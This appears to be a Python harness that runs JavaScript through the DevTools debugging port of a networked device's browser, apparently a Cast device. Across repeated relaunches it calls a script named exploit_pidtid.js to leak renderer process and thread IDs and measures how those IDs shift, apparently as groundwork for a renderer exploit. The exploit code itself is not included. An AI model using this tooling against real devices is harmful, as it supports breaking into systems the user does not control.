import subprocess, re, json, time, sys
IP='192.168.9.96'
def run(cmd, t=25):
    try:
        r=subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=t)
        return r.stdout
    except subprocess.TimeoutExpired: return ''
def cdp_alive(): return run("curl -s -m 2 http://%s:9222/json"%IP,3).strip().startswith('[')
def procs():
    out=run("timeout 15 node /tmp/getprocessinfo.mjs",16)
    try: return json.loads(out.strip().splitlines()[-1])
    except Exception: return None
def busy(ms=900):
    return run('timeout 20 node /tmp/cdp_eval.mjs "(function(){var t=Date.now(),s=0;while(Date.now()-t<%d){s+=Math.sqrt(s+1)}return s})()"'%ms,21)
def pidtid(n=25):
    for _ in range(n):
        out=run('timeout 12 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',13)
        m=re.search(r'ret=(\d+)', out)
        if m: return int(m.group(1))
        time.sleep(0.4)
    return None
def measure(tag=''):
    s1=procs()
    if s1 is None: return {'tag':tag,'err':'noprocs'}
    busy()
    r=pidtid()
    s2=procs() or []
    ours=None; best=0
    for a in s2:
        o=[x for x in s1 if x['id']==a['id']]
        d=a['cpuTime']-(o[0]['cpuTime'] if o else 0)
        if a['type']=='renderer' and d>best and d>0.35: best=d; ours=a['id']
    P=(r>>16) if r else None
    return {'tag':tag,'P':P,'T':(r&0xffff) if r else None,'G':ours,'gap':((P-ours)%4096) if (P and ours) else None,
            'renderers':[x['id'] for x in s1 if x['type']=='renderer'],'cpu':round(best,2)}
def relaunch(wait=25):
    run('timeout 25 python3 /tmp/cast_relaunch.py >/dev/null 2>&1',27)
    for _ in range(wait):
        time.sleep(1)
        if cdp_alive(): return True
    return False
if __name__=='__main__':
    n=int(sys.argv[1]) if len(sys.argv)>1 else 1
    rows=[]
    if not cdp_alive():
        relaunch()
    m=measure('init'); rows.append(m)
    for i in range(n):
        ok=relaunch(); time.sleep(1.5)
        m=measure('r%d'%i); m['ok']=ok; rows.append(m)
        prev=rows[-2]
        if prev.get('gap') is not None and m.get('gap') is not None:
            m['dgap']=(prev['gap']-m['gap'])%4096
            if prev.get('G') and m.get('G'): m['dG']=m['G']-prev['G']
            if prev.get('P') and m.get('P'): m['dP']=m['P']-prev['P']
        print(json.dumps(m), flush=True)
